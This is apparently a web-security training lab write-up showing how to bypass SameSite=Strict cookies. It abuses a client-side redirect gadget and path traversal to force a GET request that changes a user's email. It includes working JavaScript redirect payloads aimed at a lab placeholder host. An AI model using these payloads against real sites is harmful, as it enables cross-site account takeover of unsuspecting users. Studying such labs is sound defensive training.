## Lab: SameSite Strict bypass via client-side redirect

The application uses `SameSite=Strict` cookies but contains a client-side redirect gadget that can redirect users to attacker-controlled paths.

### Vulnerability
`POST /my-account/change-email` is used to update user's email but a `GET` call can also do it if invoked like `GET my-account/change-email?email=evil@0gmx.net&submit=1`


### Analysis
`SameSite=Strict` blocks cookies on cross-site requests. The bypass works because the initial cross-site request triggers a **client-side redirect**, causing a second request that the browser treats as **same-site**, so the `Strict` cookie is included.
![alt text](image-7.png)

### Attack
1. Identify a client-side redirect that uses user-controlled input. `/post/comment/confirmation?postId=1` after a few seconds the user is redirected to `/post/1`
2. Inject a path that redirects to a sensitive endpoint.
```js
<script>
    document.location = "https://YOUR-LAB-ID.web-security-academy.net/post/comment/confirmation?postId=../my-account";
</script>
```
This will redirect to:
`GET post/comment/confirmation/my-account`

3. Use `GET` url vulnerability to update user's email.
```js
<script>
    document.location = "https://YOUR-LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned%40web-security-academy.net%26submit=1";
</script>
```
![alt text](image-10.png)
![alt text](image-9.png)